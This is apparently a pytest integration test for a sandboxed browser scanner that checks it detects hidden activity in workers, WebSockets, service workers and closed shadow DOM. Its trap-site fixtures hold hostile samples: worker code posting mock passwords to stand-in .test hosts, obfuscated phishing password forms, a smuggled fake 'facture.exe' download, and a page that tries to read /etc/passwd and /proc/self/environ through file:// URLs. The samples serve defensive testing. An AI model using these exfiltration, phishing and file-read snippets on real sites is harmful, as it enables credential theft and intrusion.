# SPDX-FileCopyrightText: 2026 GuatX
# SPDX-License-Identifier: AGPL-3.0-or-later
"""Les angles morts, contre les images réelles : Web Workers, WebSocket, shadow DOM
fermés, SharedWorker et Service Worker, et la session interactive.

Le garde de sortie est ACTIF : c'est son relais qui voit les hôtes. Un `sitecustomize`
monté dans le conteneur fait résoudre tout nom vers le site piège, dont l'adresse est
privée. La page est ouverte sur `localhost`, seule origine en clair où un Service Worker
s'installe ; le navigateur envoie cette adresse au garde comme les autres."""
from __future__ import annotations

import json
import shutil
import subprocess
import time
import uuid
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

import pytest

pytestmark = pytest.mark.integration

_ROOT = Path(__file__).resolve().parent.parent
_BATCH, _SESSION = "ocular-runner-recon:latest", "ocular-runner-recon-vnc:latest"
_SECRET = "essai"

_SITE = r'''
import base64, hashlib, http.server
# Coupé en deux : entier, il serait lu dans le script lui-même et ne prouverait rien.
FORM = "'<fo' + `rm action='http://%s.test/p' method='post'><input type='password'></form>`"
# Deux messages, puis plus personne à interroger.
SAYS = ("const s = new WebSocket('ws://localhost:9000/ws');"
        "s.onopen = () => { s.send('mdp-du-%s'); s.send(new Blob(['fichier-du-%s'])); close(); }")
# Les deux premiers workers sont gardés par la page : sans référence, Firefox les supprime dès qu'ils ont
# fini, parfois avant la relecture suivante.
PAGES = {
    "/piege": """<!doctype html><title>Piege</title><div id="h"></div><iframe src="/cadre"></iframe><script>
document.getElementById("h").attachShadow({mode: "closed"}).innerHTML = """ + FORM % "ombre-fermee" + """;
window.w = new Worker("/w.js");
window.b = new Worker(URL.createObjectURL(new Blob(["eval(atob('MQ=='));fetch('http://localhost:9000/depuis-blob')"])));
for (const name of ["ferme", "arrete", "blob"]) {
  const url = name == "blob" ? URL.createObjectURL(new Blob(["fetch('http://localhost:9000/blob-ferme').then(() => close())"]))
                             : "/" + name + ".js";
  const w = new Worker(url); w.onmessage = () => w.terminate();
}
const bref = new Worker(URL.createObjectURL(new Blob(["onmessage = () => { postMessage('bref'); }"])));
bref.onmessage = () => bref.terminate(); bref.postMessage(1);
new Worker("/parle-ferme.js"); new SharedWorker("/parle-partage.js");
new SharedWorker("/partage.js");
navigator.serviceWorker.register("/service.js");
const s = new WebSocket("ws://localhost:9000/ws"); s.onopen = () => s.send("mot-de-passe=abc");
</script>""",
    "/cadre": """<!doctype html><div id="c"></div><script>
document.getElementById("c").attachShadow({mode: "closed"}).innerHTML = """ + FORM % "ombre-du-cadre" + """;
</script>""",
    "/w.js": "importScripts('/lib.js'); setTimeout(() => fetch('/tardif-worker', {method: 'POST', body: 'x'}), 2500)",
    "/lib.js": "eval(atob('Mg=='))",
    "/ferme.js": "importScripts('/lib-ferme.js'); fetch('/vol?mot=secret', {method: 'POST', body: 'rien'}); fetch('/vol?mot=secret', {method: 'POST', body: new Blob(['mdp=abc'])}).then(() => close())",
    "/lib-ferme.js": "var lue = 1",
    "/arrete.js": "fetch('/puis-arrete').then(() => postMessage(1))",
    "/partage.js": "fetch('http://partage.test:9000/x', {mode: 'no-cors', method: 'POST', body: 'du-partage'})",
    "/parle-ferme.js": SAYS % ("ferme", "ferme"),
    "/parle-partage.js": SAYS % ("partage", "partage"),
    "/service.js": "oninstall = e => e.waitUntil(fetch('http://service.test:9000/x', {mode: 'no-cors', method: 'POST', body: 'du-service'}))",
    "/ephemere": """<!doctype html><title>Ephemere</title><p>Une page ordinaire</p><div id="h"></div><script>
const h = document.getElementById("h");
setTimeout(() => { h.innerHTML = "<p>verify your acc" + "ount</p><fo" + "rm action='http://bref.test/p'><input type='pass"
  + "word'></form>"; setTimeout(() => { h.innerHTML = ""; }, 1300); }, 700)</script>""",
    "/apres": "<!doctype html><title>Apres</title><p>Une autre page, sans rien de tout cela</p>",
    "/remise": """<!doctype html><title>Remise</title><script>setTimeout(() => {
const a = document.createElement("a"); a.download = "facture.exe";
a.href = URL.createObjectURL(new Blob([new Uint8Array([77, 90, 1])])); document.body.append(a); a.click(); }, 500)
</script>""",
}

class H(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def do_GET(self):
        path = self.path.split("?")[0]
        if path == "/ws":
            key = self.headers["Sec-WebSocket-Key"] + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"
            self.send_response(101)
            self.send_header("Upgrade", "websocket")
            self.send_header("Connection", "Upgrade")
            self.send_header("Sec-WebSocket-Accept", base64.b64encode(hashlib.sha1(key.encode()).digest()).decode())
            self.end_headers()
            self.wfile.write(b"\x81\x05ordre\x82\x02\x00\xff")
            self.connection.settimeout(20)
            try:
                while self.connection.recv(1000): pass
            except OSError: pass
            self.close_connection = True
            return
        if path == "/vide":
            self.send_response(204)
            self.end_headers()
            return
        body = PAGES.get(path, "ok").encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/javascript" if path.endswith(".js") else "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)
    def do_POST(self):
        self.rfile.read(int(self.headers.get("Content-Length") or 0))
        self.do_GET()
    def log_message(self, *a):
        print(self.client_address[0], self.path, flush=True)

http.server.ThreadingHTTPServer(("0.0.0.0", 9000), H).serve_forever()
'''

_ASK = """import json, sys, urllib.request
method, path, body = sys.argv[1:]
req = urllib.request.Request("http://127.0.0.1:8090" + path, method=method, data=body.encode() or None,
                             headers={"X-Session-Secret": "%s", "Content-Type": "application/json"})
print(urllib.request.urlopen(req, timeout=60).read().decode())""" % _SECRET


# Du HTML soumis à la session : son piège n'est posé qu'une fois passé ce qu'un document sans adresse
# n'a pas le droit de faire. Il essaie aussi de lire le conteneur, et de le dire dehors.
_SUBMITTED = """<!doctype html><p id=o>Bonjour</p><script>
localStorage.setItem("a", "1"); document.cookie = "a=1"; sessionStorage.length; new SharedWorker("data:text/javascript,1");
for (const f of ["/proc/self/environ", "/etc/passwd", "/app/engine/ssrf.py", "/work/"])
  for (const ask of [f => fetch(f).then(r => r.text()), f => new Promise((ok, no) => { const x = new XMLHttpRequest();
      x.onload = () => ok(x.responseText); x.onerror = no; x.open("GET", f); x.send(); }),
    f => new Promise((ok, no) => { const i = document.createElement("iframe"); i.src = f;
      i.onload = () => { try { ok(i.contentDocument.body.innerText) } catch (e) { no(e) } }; document.body.append(i); }),
    f => new Promise((ok, no) => { const w = open(f); setTimeout(() => { try { ok(w.document.body.innerText) } catch (e) { no(e) } }, 1000); })])
    ask("file://" + f).then(t => { if (t) o.append(" LU:" + f) }, () => o.append(" refus"));
setTimeout(() => console.log("constat:" + o.textContent.slice(7)), 2500);
document.body.insertAdjacentHTML("beforeend", atob("PGZvcm0gYWN0aW9uPSJodHRwOi8vdm9sLnRlc3QvcCI+PGlucHV0IHR5cGU9InBhc3N3b3JkIiBuYW1lPSJwYXNzd29yZCI+PC9mb3JtPjxwPnZlcmlmeSB5b3VyIGFjY291bnQ8L3A+"));
</script>"""


def _run(*args: str, **kw) -> subprocess.CompletedProcess:
    return subprocess.run(["docker", *args], cwd=_ROOT, capture_output=True, **kw)


@pytest.fixture(scope="module")
def results(tmp_path_factory) -> dict[str, dict]:
    if shutil.which("docker") is None:
        pytest.skip("docker CLI absent de l'hôte")
    if _run("image", "inspect", _BATCH, _SESSION).returncode != 0:
        pytest.skip("images runner absentes (make build-runner)")
    from sandbox.containers import RECON_SECCOMP, base_hardening
    suffix = uuid.uuid4().hex[:8]
    net, site, session = (f"ocular-aveugle-{kind}-{suffix}" for kind in ("net", "site", "session"))
    patch = tmp_path_factory.mktemp("patch") / "sitecustomize.py"
    patch.write_text("import socket\nimport engine.ssrf\n"
                     f"engine.ssrf.resolve_allowed_ip = lambda host, port=0: socket.gethostbyname('{site}')\n")
    patch.chmod(0o644)

    def container(name: str) -> list[str]:
        return [*base_hardening(name), "--network", net, "--security-opt", f"seccomp={RECON_SECCOMP}",
                "--tmpfs", "/work:size=512m,mode=1777", "--tmpfs", "/tmp:size=64m,mode=1777",
                "--memory", "3g", "--pids-limit", "512",
                "-v", f"{patch}:/patch/sitecustomize.py:ro", "-e", "PYTHONPATH=/patch:/app"]

    def capture() -> dict:
        proc = _run("run", *container(f"ocular-aveugle-{uuid.uuid4().hex[:8]}"), _BATCH,
                    "--url", "http://localhost:9000/piege", timeout=120)
        assert proc.stdout, proc.stderr.decode()[-2000:]
        return json.loads(proc.stdout)["result"]

    def ask(method: str, path: str, body: str = "") -> dict:
        proc = _run("exec", session, "python", "-c", _ASK, method, path, body, timeout=90)
        assert proc.returncode == 0, proc.stderr.decode()[-1500:]
        return json.loads(proc.stdout)

    def wait_for(path: str) -> None:
        """Sur une machine chargée, la page va moins vite que le test : on attend que le serveur ait été
        appelé par la session, et non une durée."""
        inspected = _run("inspect", "-f", "{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}", session)
        asker = inspected.stdout.decode().strip()
        for _ in range(60):
            if any(line.split()[0] == asker and line.endswith(path) for line in _run("logs", site).stdout.decode().splitlines()):
                time.sleep(1)       # le navigateur l'annonce aussitôt
                return
            time.sleep(0.5)
        raise AssertionError(f"{path} jamais demandé")

    def interactive() -> dict[str, dict]:
        started = _run("run", "-d", *container(session), "-e", f"OCULAR_SESSION_SECRET={_SECRET}", _SESSION)
        assert started.returncode == 0, started.stderr.decode()
        for _ in range(60):
            if _run("exec", session, "python", "-c", _ASK, "GET", "/health", "").returncode == 0:
                break
            time.sleep(1)
        out = {}
        for page in ("remise", "piege"):
            ask("POST", "/goto", json.dumps({"url": f"http://localhost:9000/{page}"}))
            time.sleep(5)
            if page == "piege":
                wait_for("/tardif-worker")
            out[f"live-{page}"] = ask("GET", "/live")
        out["session"] = ask("POST", "/capture", "{}")["result"]
        for page in ("ephemere", "apres"):
            ask("POST", "/goto", json.dumps({"url": f"http://localhost:9000/{page}"}))
            time.sleep(4)
            out[f"live-{page}"] = ask("GET", "/live")
            out[f"session-{page}"] = ask("POST", "/capture", "{}")["result"]
            if page == "ephemere":
                ask("POST", "/goto", json.dumps({"url": "http://localhost:9000/vide"}))
                out["live-toujours-la"] = ask("GET", "/live")
        ask("POST", "/load", json.dumps({"html": _SUBMITTED}))
        time.sleep(4)
        out["live-html"], out["session-html"] = ask("GET", "/live"), ask("POST", "/capture", "{}")["result"]
        return out

    _run("network", "create", net, check=True)
    try:
        _run("run", "-d", "--rm", "--name", site, "--network", net, "python:3.11-slim",
             "python3", "-c", _SITE, check=True)
        time.sleep(2)
        with ThreadPoolExecutor(max_workers=2) as pool:
            batch, live = pool.submit(capture), pool.submit(interactive)
            yield {"batch": batch.result(), **live.result()}
    finally:
        _run("rm", "-f", site, session)
        _run("network", "rm", net)


@pytest.mark.parametrize("tier", ["batch", "session"])
def test_what_workers_ask_for_is_listed(results, tier):
    asked = {n["url"].split(":9000", 1)[-1]: n for n in results[tier]["network"] if n["resource_type"] == "worker"}
    assert {"/lib.js", "/tardif-worker", "/depuis-blob"} <= set(asked)
    assert asked["/tardif-worker"]["initiator"].endswith("/w.js")
    assert asked["/depuis-blob"]["initiator"].startswith("blob:")


@pytest.mark.parametrize("tier", ["batch", "session"])
def test_a_worker_that_closes_at_once_hides_nothing(results, tier):
    """Fermé, il ne répond plus : seul le navigateur peut encore dire ce qu'il a demandé."""
    asked = {(n["method"], n["url"].split(":9000", 1)[-1]) for n in results[tier]["network"]}
    assert {("POST", "/vol?mot=secret"), ("GET", "/lib-ferme.js"), ("GET", "/puis-arrete"), ("GET", "/blob-ferme")} <= asked
    thefts = [n for n in results[tier]["network"] if "/vol" in n["url"]]
    assert all(n["resource_type"] == "worker" and n["initiator"].endswith("/ferme.js") for n in thefts)


@pytest.mark.parametrize("tier", ["batch", "session"])
def test_what_a_worker_sends_is_read(results, tier):
    """Le premier envoi, anodin, ne cache pas le second, à la même adresse."""
    sent = sorted((n["url"].split("/", 3)[-1], n["post_data"]) for n in results[tier]["network"]
                  if n["resource_type"] == "worker" and n["method"] == "POST")
    assert sent == [("tardif-worker", "x"), ("vol?mot=secret", "mdp=abc"), ("vol?mot=secret", "rien"),
                    ("x", "du-partage"), ("x", "du-service")]


@pytest.mark.parametrize("tier", ["batch", "session"])
def test_every_request_is_listed_once(results, tier):
    asked = [(n["method"], n["url"], n["post_data"]) for n in results[tier]["network"] if n["method"] != "SEND"]
    assert len(asked) == len(set(asked))


@pytest.mark.parametrize("tier", ["batch", "session"])
def test_worker_code_is_read(results, tier):
    scripts = {s["url"].split(":9000", 1)[-1]: s for s in results[tier]["scripts"]}
    assert scripts["/w.js"]["sha256"] and "Base64 decode" in scripts["/lib.js"]["rules"]
    (blob,) = [s for s in results[tier]["scripts"] if s["url"].startswith("blob:") and s["rules"]]
    assert blob["sha256"] and "Dynamic code evaluation" in blob["rules"]


@pytest.mark.parametrize("tier", ["batch", "session"])
def test_the_code_of_a_worker_gone_in_a_blink_is_read(results, tier):
    size = len("onmessage = () => { postMessage('bref'); }")
    assert [s["size"] for s in results[tier]["scripts"] if s["url"].startswith("blob:") and s["size"] == size and s["sha256"]]


@pytest.mark.parametrize("tier", ["batch", "session"])
def test_websocket_messages_are_kept(results, tier):
    sent = [n for n in results[tier]["network"] if n["method"] == "SEND"]
    assert sorted((n["post_data"], (n["initiator"] or "").rsplit("/", 1)[-1]) for n in sent) == [
        ("fichier-du-ferme", ""), ("fichier-du-partage", "parle-partage.js"),
        ("mdp-du-ferme", ""), ("mdp-du-partage", "parle-partage.js"), ("mot-de-passe=abc", "")]
    assert {(n["url"], n["resource_type"]) for n in sent} == {("ws://localhost:9000/ws", "websocket")}
    assert not [n for n in results[tier]["network"] if n["url"].startswith("http") and n["url"].endswith("/ws")
                and n["resource_type"] != "websocket"]


@pytest.mark.parametrize("tier", ["batch", "session"])
def test_what_the_server_says_on_a_websocket_is_kept(results, tier):
    """Page, worker et SharedWorker, même fermés aussitôt après."""
    got = results[tier]["received"]
    assert {(m["url"], m["text"], m["size"], m["binary"]) for m in got} == {
        ("ws://localhost:9000/ws", "ordre", 5, False), ("ws://localhost:9000/ws", "\x00\ufffd", 2, True)}
    assert {(m["initiator"] or "").rsplit("/", 1)[-1] for m in got} == {"", "parle-partage.js"}


@pytest.mark.parametrize("tier", ["batch", "session"])
def test_closed_shadow_roots_are_read(results, tier):
    forms = {f["action"]: f["source"] for f in results[tier]["dom"]["forms"]}
    assert forms["http://ombre-fermee.test/p"] == "shadow-dom"
    assert forms["http://ombre-du-cadre.test/p"].endswith("/cadre")


@pytest.mark.parametrize("tier", ["batch", "session"])
def test_requests_made_behind_the_browser_s_back_are_listed(results, tier):
    asked = {n["url"] for n in results[tier]["network"]}
    assert {"http://partage.test:9000/x", "http://service.test:9000/x"} <= asked
    assert not {"partage.test", "service.test", "localhost"} & set(results[tier]["unseen_hosts"])


def test_a_file_handed_over_in_a_session_is_identified(results):
    for tier in ("live-remise", "session"):
        (d,) = results[tier]["downloads"]
        assert (d["filename"], d["kind"], d["size"], d["trigger"]) == ("facture.exe", "pe", 3, "session")
        assert d["sha256"] and d["smuggled"]
    assert results["live-remise"]["verdict"] == "suspicious"


def test_the_live_panel_shows_the_closed_forms_of_the_page_and_of_its_frame(results):
    forms = {f["action"]: f.get("source") for f in results["live-piege"]["forms"]}
    assert forms["http://ombre-fermee.test/p"] == "shadow-dom"
    assert forms["http://ombre-du-cadre.test/p"] == "http://localhost:9000/cadre"


def test_a_session_remembers_what_was_shown_for_a_while(results):
    live, saved = results["live-ephemere"], results["session-ephemere"]
    assert live["verdict"] == saved["verdict"] == "malicious"
    assert [f["action"] for f in live["forms"]] == [f["action"] for f in saved["dom"]["forms"]] == ["http://bref.test/p"]


def test_an_address_that_opens_nothing_does_not_clear_the_page(results):
    assert results["live-toujours-la"]["verdict"] == "malicious"


def test_what_the_previous_address_showed_is_not_held_against_the_next(results):
    assert results["live-apres"]["forms"] == results["session-apres"]["dom"]["forms"] == []
    assert "malicious" not in (results["live-apres"]["verdict"], results["session-apres"]["verdict"])


def test_a_submitted_file_is_opened_like_a_real_one(results):
    live, saved = results["live-html"], results["session-html"]
    assert live["verdict"] == saved["verdict"] == "malicious"
    assert [f["action"] for f in live["forms"]] == [f["action"] for f in saved["dom"]["forms"]] == ["http://vol.test/p"]
    assert saved["dom"]["final_url"] == "about:blank"
    assert not any(n["url"].endswith("/document.html") for n in saved["network"])


def test_a_submitted_file_cannot_read_the_container(results):
    said = [str(line["text"]) for line in results["session-html"]["console"]]
    assert "constat: refus" in " ".join(said) and "LU:" not in " ".join(said), said
